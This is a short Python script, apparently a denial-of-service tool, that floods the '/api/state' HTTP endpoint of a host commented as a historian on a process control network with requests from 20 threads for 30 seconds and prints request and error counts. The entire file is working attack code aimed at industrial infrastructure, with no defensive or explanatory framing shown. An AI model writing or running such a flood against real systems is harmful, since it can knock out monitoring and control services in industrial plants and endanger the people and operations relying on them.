import threading
import time
import http.client

TARGET_IP = "192.168.1.200"   # historian, PCN network
TARGET_PORT = 8000
PATH = "/api/state"
NUM_THREADS = 20
DURATION = 30                  # seconds

stop_flag = threading.Event()
stats = {"requests": 0, "errors": 0}
lock = threading.Lock()

def flood_worker():
    while not stop_flag.is_set():
        try:
            conn = http.client.HTTPConnection(TARGET_IP, TARGET_PORT, timeout=1.0)
            conn.request("GET", PATH)
            resp = conn.getresponse()
            resp.read()
            conn.close()
            with lock:
                stats["requests"] += 1
        except Exception:
            with lock:
                stats["errors"] += 1

def main():
    print(f"Flooding {TARGET_IP}:{TARGET_PORT}{PATH} with {NUM_THREADS} threads for {DURATION}s")
    threads = [threading.Thread(target=flood_worker) for _ in range(NUM_THREADS)]
    start = time.time()
    for t in threads:
        t.start()

    while time.time() - start < DURATION:
        time.sleep(1)
        with lock:
            print(f"[{int(time.time()-start)}s] requests={stats['requests']} errors={stats['errors']}")

    stop_flag.set()
    for t in threads:
        t.join()
    print(f"Done. requests={stats['requests']} errors={stats['errors']}")

if __name__ == "__main__":
    main()
